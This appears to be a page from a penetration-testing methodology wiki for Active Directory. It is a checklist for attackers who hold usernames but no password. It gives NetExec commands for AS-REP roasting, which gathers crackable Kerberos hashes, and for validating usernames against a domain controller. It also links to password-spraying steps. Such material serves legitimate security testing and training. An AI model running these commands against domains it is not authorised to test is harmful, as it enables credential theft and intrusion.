# Username - No Password

Use this checklist when you have a username or user list, but no valid password.

## Checklist

- [ ] Test for [AS-REP Roasting](asreproasting.md) (accounts without Kerberos pre-authentication):
  ```bash
  nxc ldap <DC_IP> -u <USERS_FILE> -p '' --asreproast <ASREP_OUTPUT>
  ```
- [ ] Validate usernames via SMB/Kerberos response differences (`--continue-on-success`) and confirm with a second check:
  ```bash
  nxc smb <DC_IP> -u <USERS_FILE> -p '' --continue-on-success
  ```
- [ ] Check password policy and lockout threshold before any spraying — see [Password Spraying](password-spraying.md).
- [ ] Once you recover valid credentials, move to [Username and Password](username-and-password.md).
